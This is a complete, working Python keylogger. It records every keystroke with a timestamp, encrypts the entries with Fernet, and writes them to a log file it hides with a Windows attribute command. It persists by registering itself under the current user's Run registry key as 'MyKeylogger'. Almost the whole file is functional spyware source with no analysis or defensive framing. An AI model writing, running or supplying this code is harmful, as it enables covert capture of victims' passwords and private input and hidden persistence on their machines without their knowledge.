from pynput import keyboard
from cryptography.fernet import Fernet
from datetime import datetime
import os
import sys

LOG_FILE = "key_log.txt"

# Load encryption key
with open("key.key", "rb") as key_file:
    key = key_file.read()
cipher = Fernet(key)

# Hide log file (Windows only)
if os.name == 'nt' and not os.path.exists(LOG_FILE):
    open(LOG_FILE, 'w').close()
    os.system(f'attrib +h {LOG_FILE}')

# Add to startup (Windows only)
def add_to_startup(script_path):
    try:
        import winreg
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                             r"Software\Microsoft\Windows\CurrentVersion\Run",
                             0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, "MyKeylogger", 0, winreg.REG_SZ, script_path)
        winreg.CloseKey(key)
    except Exception as e:
        print(f"Startup registration failed: {e}")

add_to_startup(sys.executable + " " + os.path.abspath(__file__))

# Log keystrokes
def on_press(key):
    timestamp = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
    try:
        log_entry = f"{timestamp} - {key.char}\n"
    except AttributeError:
        log_entry = f"{timestamp} - [{key}]\n"

    encrypted = cipher.encrypt(log_entry.encode())
    with open(LOG_FILE, "ab") as f:
        f.write(encrypted + b"\n")

# Start listener
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()